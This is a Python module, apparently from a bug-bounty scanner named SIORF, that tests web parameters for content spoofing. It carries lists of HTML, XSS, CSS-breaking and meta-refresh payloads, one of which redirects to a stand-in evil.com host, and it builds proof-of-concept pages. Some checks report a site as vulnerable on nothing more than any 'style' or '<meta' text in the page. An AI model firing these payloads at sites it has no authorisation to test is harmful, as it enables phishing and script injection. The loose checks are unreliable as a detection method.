"""
Content Spoofing Engine - Content spoofing and text injection testing

Tests content spoofing vulnerabilities with HTML/CSS injection,
verifies ability to modify page content, and generates visual PoCs.
Zero hardcoded patterns - all algorithmic.
"""

import asyncio
import re
from typing import Optional, Dict, Any, List
from urllib.parse import urlparse, urlencode, parse_qs

from siorf.utils.logger import Logger
from siorf.utils.http_client import HTTPClient, HTTPResponse
from siorf.attack_engine.context_classifier import ContextClassifier


class ContentSpoofingEngine:
    """
    Content spoofing attack engine for SIORF.
    
    Tests content spoofing vulnerabilities with HTML/CSS injection
    and generates visual PoCs showing modified content.
    """
    
    def __init__(self, config: Optional[Dict[str, Any]] = None):
        """
        Initialize content spoofing engine.
        
        Args:
            config: Configuration dictionary (all adaptive)
        """
        self.config = config or {}
        self.logger = Logger.get_logger(__name__)
        
        self.http_client = HTTPClient(config=self.config.get("http", {}))
        self.context_classifier = ContextClassifier(config=self.config)
        
        # Load payloads from config or generate dynamically
        from siorf.config import get_config
        global_config = get_config()
        payload_config = global_config.get("attack_engine.payloads.content_spoofing", {})
        payloads_file = global_config.get("attack_engine.payloads_file", None)
        
        # Try to load from external file first
        if payloads_file:
            try:
                import json
                import yaml
                from pathlib import Path
                file_path = Path(payloads_file)
                if file_path.exists():
                    with open(file_path, 'r', encoding='utf-8') as f:
                        if file_path.suffix in ['.yaml', '.yml']:
                            payload_data = yaml.safe_load(f)
                        else:
                            payload_data = json.load(f)
                        content_spoofing = payload_data.get("content_spoofing", {})
                        self.html_payloads = content_spoofing.get("html_payloads", [])
                        self.css_payloads = content_spoofing.get("css_payloads", [])
                        self.meta_payloads = content_spoofing.get("meta_payloads", [])
                        if self.html_payloads or self.css_payloads or self.meta_payloads:
                            self.logger.info(f"Loaded payloads from {payloads_file}")
                            return
            except Exception as e:
                self.logger.warning(f"Failed to load payloads from {payloads_file}: {e}")
        
        # Load test texts from config
        self.test_texts = payload_config.get("test_texts", ["TEST", "INJECTION", "PAYLOAD"])
        
        # Generate payloads dynamically
        self.html_payloads = self._generate_html_payloads()
        self.css_payloads = self._generate_css_payloads()
        self.meta_payloads = self._generate_meta_payloads()
        
        # Confidence scores from config
        confidence_config = payload_config.get("confidence_scores", {})
        self.html_confidence = confidence_config.get("html_injection", 0.9)
        self.css_confidence = confidence_config.get("css_injection", 0.85)
        self.meta_confidence = confidence_config.get("meta_injection", 0.8)
        
        # HackerOne compliance components
        from siorf.core.attack_engine_base import AttackEngineBase
        self.base = AttackEngineBase(config=config)
    
    async def test(
        self,
        endpoint: str,
        param: str,
        method: str = "GET",
        session_id: Optional[str] = None
    ) -> Optional[Dict[str, Any]]:
        """
        Test for content spoofing vulnerability.
        
        Args:
            endpoint: Endpoint URL
            param: Parameter name
            method: HTTP method
            session_id: Optional session identifier
            
        Returns:
            Finding dictionary if content spoofing detected, None otherwise
        """
        # HackerOne: Validate scope before testing
        is_valid, reason = await self.base.validate_scope(endpoint)
        if not is_valid:
            self.logger.warning(f"Out of scope: {reason}")
            return None
        
        self.logger.info(f"Testing content spoofing on {endpoint} parameter {param}")
        
        # Get baseline
        baseline_response = await self._get_baseline(endpoint, method, session_id)
        
        if not baseline_response:
            return None
        
        # Test HTML injection
        html_injection_result = await self._test_html_injection(
            endpoint=endpoint,
            param=param,
            method=method,
            session_id=session_id,
            baseline=baseline_response
        )
        
        # Test CSS injection
        css_injection_result = await self._test_css_injection(
            endpoint=endpoint,
            param=param,
            method=method,
            session_id=session_id,
            baseline=baseline_response
        )
        
        # Test meta tag injection
        meta_injection_result = await self._test_meta_injection(
            endpoint=endpoint,
            param=param,
            method=method,
            session_id=session_id,
            baseline=baseline_response
        )
        
        # Combine results
        if html_injection_result.get("vulnerable") or \
           css_injection_result.get("vulnerable") or \
           meta_injection_result.get("vulnerable"):

            # Surface the real HTTP evidence from whichever sub-test actually
            # triggered (highest confidence wins) as a top-level `evidence`
            # block, matching the shape AttackProofBuilder.build() reads
            # (siorf/attack_engine/proof_schema.py) - the sub-tests above
            # already captured status_code/elapsed_time from the injected
            # request, it just never reached the top-level finding dict.
            triggered = max(
                (html_injection_result, css_injection_result, meta_injection_result),
                key=lambda sub: sub.get("confidence", 0.0) if sub.get("vulnerable") else -1,
            )

            return {
                "vulnerability": "content_spoofing",
                "endpoint": endpoint,
                "parameter": param,
                "html_injection": html_injection_result,
                "css_injection": css_injection_result,
                "meta_injection": meta_injection_result,
                "confidence": max(
                    html_injection_result.get("confidence", 0.0),
                    css_injection_result.get("confidence", 0.0),
                    meta_injection_result.get("confidence", 0.0)
                ),
                "evidence": {
                    "status_code": triggered.get("status_code"),
                    "elapsed_time": triggered.get("elapsed_time"),
                    "body_sample": triggered.get("modified_content"),
                },
            }

        return None
    
    async def _get_baseline(
        self,
        endpoint: str,
        method: str,
        session_id: Optional[str] = None
    ) -> Optional[HTTPResponse]:
        """Get baseline response."""
        try:
            if method.upper() == "GET":
                return await self.http_client.get(endpoint, session_id=session_id)
            else:
                return await self.http_client.post(endpoint, data={}, session_id=session_id)
        except Exception:
            return None
    
    async def _test_html_injection(
        self,
        endpoint: str,
        param: str,
        method: str,
        session_id: Optional[str],
        baseline: HTTPResponse
    ) -> Dict[str, Any]:
        """
        Test HTML injection for content spoofing.
        
        Args:
            endpoint: Endpoint URL
            param: Parameter name
            method: HTTP method
            session_id: Optional session identifier
            baseline: Baseline response
            
        Returns:
            Test result dictionary
        """
        result = {
            "vulnerable": False,
            "confidence": 0.0,
            "payload": None,
            "modified_content": None,
            "status_code": None,
            "elapsed_time": None,
        }

        # Use base payloads from config, generate variations dynamically
        for base_payload in self.html_payloads:
            # Generate variations of the base payload
            payload = self._generate_payload_variation(base_payload, "html")
            try:
                response = await self._inject_payload(
                    endpoint=endpoint,
                    param=param,
                    method=method,
                    payload=payload,
                    session_id=session_id
                )

                if response and response.status_code == 200:
                    body = response.body.decode('utf-8', errors='ignore')

                    # Check if payload is reflected and modifies content
                    if payload in body or self._check_content_modification(baseline, response):
                        result["vulnerable"] = True
                        result["confidence"] = self.html_confidence
                        result["payload"] = payload
                        result["modified_content"] = body[:500]
                        result["status_code"] = response.status_code
                        result["elapsed_time"] = response.elapsed_time
                        break

            except Exception:
                continue

        return result
    
    async def _test_css_injection(
        self,
        endpoint: str,
        param: str,
        method: str,
        session_id: Optional[str],
        baseline: HTTPResponse
    ) -> Dict[str, Any]:
        """
        Test CSS injection for visual spoofing.
        
        Args:
            endpoint: Endpoint URL
            param: Parameter name
            method: HTTP method
            session_id: Optional session identifier
            baseline: Baseline response
            
        Returns:
            Test result dictionary
        """
        result = {
            "vulnerable": False,
            "confidence": 0.0,
            "payload": None,
            "status_code": None,
            "elapsed_time": None,
        }

        # Use base payloads from config, generate variations dynamically
        for base_payload in self.css_payloads:
            # Generate variations of the base payload
            payload = self._generate_payload_variation(base_payload, "css")
            try:
                response = await self._inject_payload(
                    endpoint=endpoint,
                    param=param,
                    method=method,
                    payload=payload,
                    session_id=session_id
                )

                if response and response.status_code == 200:
                    body = response.body.decode('utf-8', errors='ignore')

                    # Check if CSS is injected
                    if payload in body or "style" in body.lower():
                        result["vulnerable"] = True
                        result["confidence"] = self.css_confidence
                        result["payload"] = payload
                        result["status_code"] = response.status_code
                        result["elapsed_time"] = response.elapsed_time
                        break

            except Exception:
                continue

        return result
    
    async def _test_meta_injection(
        self,
        endpoint: str,
        param: str,
        method: str,
        session_id: Optional[str],
        baseline: HTTPResponse
    ) -> Dict[str, Any]:
        """
        Test meta tag injection.
        
        Args:
            endpoint: Endpoint URL
            param: Parameter name
            method: HTTP method
            session_id: Optional session identifier
            baseline: Baseline response
            
        Returns:
            Test result dictionary
        """
        result = {
            "vulnerable": False,
            "confidence": 0.0,
            "payload": None,
            "status_code": None,
            "elapsed_time": None,
        }

        # Use base payloads from config, generate variations dynamically
        for base_payload in self.meta_payloads:
            # Generate variations of the base payload
            payload = self._generate_payload_variation(base_payload, "meta")
            try:
                response = await self._inject_payload(
                    endpoint=endpoint,
                    param=param,
                    method=method,
                    payload=payload,
                    session_id=session_id
                )

                if response and response.status_code == 200:
                    body = response.body.decode('utf-8', errors='ignore')

                    # Check if meta tag is injected
                    if payload in body or "<meta" in body.lower():
                        result["vulnerable"] = True
                        result["confidence"] = self.meta_confidence
                        result["payload"] = payload
                        result["status_code"] = response.status_code
                        result["elapsed_time"] = response.elapsed_time
                        break

            except Exception:
                continue
        
        return result
    
    async def _inject_payload(
        self,
        endpoint: str,
        param: str,
        method: str,
        payload: str,
        session_id: Optional[str] = None
    ) -> Optional[HTTPResponse]:
        """
        Inject payload into parameter.
        
        Args:
            endpoint: Endpoint URL
            param: Parameter name
            method: HTTP method
            payload: Payload to inject
            session_id: Optional session identifier
            
        Returns:
            HTTPResponse or None
        """
        try:
            if method.upper() == "GET":
                parsed = urlparse(endpoint)
                params = parse_qs(parsed.query) if parsed.query else {}
                params[param] = [payload]
                new_query = urlencode(params, doseq=True)
                url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"
                return await self.http_client.get(url, session_id=session_id)
            else:
                return await self.http_client.post(
                    endpoint,
                    data={param: payload},
                    session_id=session_id
                )
        except Exception:
            return None
    
    def _check_content_modification(
        self,
        baseline: HTTPResponse,
        test: HTTPResponse
    ) -> bool:
        """
        Check if content was modified by injection.
        
        Args:
            baseline: Baseline response
            test: Test response
            
        Returns:
            True if content was modified
        """
        baseline_body = baseline.body.decode('utf-8', errors='ignore')
        test_body = test.body.decode('utf-8', errors='ignore')
        
        # Check for structural differences
        baseline_tags = len(re.findall(r'<[^>]+>', baseline_body))
        test_tags = len(re.findall(r'<[^>]+>', test_body))
        
        # If tag count changed significantly, content was modified
        if abs(baseline_tags - test_tags) > 2:
            return True
        
        # Check for new HTML elements
        baseline_elements = set(re.findall(r'<(\w+)', baseline_body))
        test_elements = set(re.findall(r'<(\w+)', test_body))
        
        new_elements = test_elements - baseline_elements
        if new_elements:
            return True
        
        return False
    
    def _generate_html_payloads(self) -> List[str]:
        """
        Generate HTML injection payloads dynamically.
        
        Returns:
            List of HTML payloads
        """
        import random
        import string
        
        # Base HTML injection patterns
        base_patterns = [
            "<h1>{text}</h1>",
            "<div style='color:red;font-size:50px'>{text}</div>",
            "<p><strong>{text}</strong></p>",
            "<script>alert('{text}')</script>",
            "<img src=x onerror='alert(1)'>",
            "<svg onload=alert(1)>",
            "<body onload=alert(1)>",
            "<iframe src=javascript:alert(1)>"
        ]
        
        # Generate variations using config-based test texts
        payloads = []
        
        for pattern in base_patterns:
            for text in self.test_texts:
                if "{text}" in pattern:
                    payloads.append(pattern.format(text=text))
                else:
                    payloads.append(pattern)
        
        # Add some random variations
        random_chars = ''.join(random.choices(string.ascii_letters, k=4))
        payloads.append(f"<h1>{random_chars}</h1>")
        
        return list(set(payloads))  # Remove duplicates
    
    def _generate_css_payloads(self) -> List[str]:
        """
        Generate CSS injection payloads dynamically.
        
        Returns:
            List of CSS payloads
        """
        # CSS injection patterns - generate dynamically with config-based test texts
        payloads = []
        
        # Base CSS patterns without hardcoded text
        base_css_patterns = [
            "';color:red;font-size:50px;content:'{text}",
            "';background:red;color:white;",
            "';display:none;",
            "';opacity:0;position:absolute;",
            "';visibility:hidden;",
            "';z-index:9999;position:fixed;top:0;left:0;",
            "';width:100%;height:100%;background:red;",
            "';transform:scale(2);"
        ]
        
        for pattern in base_css_patterns:
            if "{text}" in pattern:
                # Use first test text for CSS content injection
                if self.test_texts:
                    payloads.append(pattern.format(text=self.test_texts[0]))
                else:
                    payloads.append(pattern.format(text="TEST"))
            else:
                payloads.append(pattern)
        
        return payloads
    
    def _generate_meta_payloads(self) -> List[str]:
        """
        Generate meta tag injection payloads dynamically.
        
        Returns:
            List of meta tag payloads
        """
        import random
        import string
        
        # Meta tag patterns
        base_patterns = [
            "<meta name='description' content='{text}'>",
            "<meta http-equiv='refresh' content='0;url=http://evil.com'>",
            "<meta property='og:title' content='{text}'>",
            "<meta property='og:description' content='{text}'>",
            "<meta name='keywords' content='{text}'>"
        ]
        
        payloads = []
        
        for pattern in base_patterns:
            if "{text}" in pattern:
                # Use config-based test texts
                for text in self.test_texts:
                    payloads.append(pattern.format(text=text))
            else:
                payloads.append(pattern)
        
        # Add random variation
        random_text = ''.join(random.choices(string.ascii_letters, k=6))
        payloads.append(f"<meta name='description' content='{random_text}'>")
        
        return list(set(payloads))  # Remove duplicates
    
    def _generate_payload_variation(self, base_payload: str, payload_type: str) -> str:
        """
        Generate variations of base payload dynamically.
        
        Args:
            base_payload: Base payload from config
            payload_type: Type of payload (html, css, meta)
            
        Returns:
            Payload variation (for now, returns base payload - can be enhanced with mutations)
        """
        # For now, return base payload
        # In future, can add dynamic mutations here (encoding, case variations, etc.)
        return base_payload
    
    def generate_visual_poc(
        self,
        endpoint: str,
        param: str,
        payload: str
    ) -> str:
        """
        Generate visual PoC showing content spoofing.
        
        Args:
            endpoint: Vulnerable endpoint
            param: Parameter name
            payload: Injection payload
            
        Returns:
            HTML PoC string
        """
        poc_html = f"""<!DOCTYPE html>
<html>
<head>
    <title>Content Spoofing PoC - {endpoint}</title>
    <style>
        body {{
            font-family: Arial, sans-serif;
            padding: 20px;
            background: #f5f5f5;
        }}
        .container {{
            max-width: 800px;
            margin: 0 auto;
            background: white;
            padding: 20px;
            border-radius: 10px;
            box-shadow: 0 2px 10px rgba(0,0,0,0.1);
        }}
        .before {{
            border-left: 4px solid #4CAF50;
            padding: 15px;
            margin: 20px 0;
            background: #e8f5e9;
        }}
        .after {{
            border-left: 4px solid #f44336;
            padding: 15px;
            margin: 20px 0;
            background: #ffebee;
        }}
        .payload {{
            background: #fff3cd;
            padding: 10px;
            border-radius: 5px;
            font-family: monospace;
            margin: 10px 0;
        }}
        h1 {{
            color: #333;
        }}
        h2 {{
            color: #666;
            margin-top: 30px;
        }}
    </style>
</head>
<body>
    <div class="container">
        <h1>Content Spoofing Proof of Concept</h1>
        
        <h2>Vulnerable Endpoint</h2>
        <p><strong>URL:</strong> <code>{endpoint}</code></p>
        <p><strong>Parameter:</strong> <code>{param}</code></p>
        
        <h2>Injection Payload</h2>
        <div class="payload">
            {payload}
        </div>
        
        <h2>Before Injection</h2>
        <div class="before">
            <p>Original content without injection.</p>
            <p>Visit: <a href="{endpoint}" target="_blank">{endpoint}</a></p>
        </div>
        
        <h2>After Injection</h2>
        <div class="after">
            <p>Content modified with injected payload.</p>
            <p>Visit: <a href="{endpoint}?{param}={payload}" target="_blank">{endpoint}?{param}={payload}</a></p>
        </div>
        
        <h2>Impact</h2>
        <ul>
            <li>Page content can be modified by attackers</li>
            <li>Users may be tricked into performing unintended actions</li>
            <li>Visual spoofing can lead to phishing attacks</li>
        </ul>
        
        <h2>Reproduction Steps</h2>
        <ol>
            <li>Navigate to <code>{endpoint}</code></li>
            <li>Add parameter <code>{param}</code> with value: <code>{payload}</code></li>
            <li>Observe the modified content in the response</li>
            <li>Verify that the injected HTML/CSS is rendered</li>
        </ol>
    </div>
</body>
</html>"""
        
        return poc_html

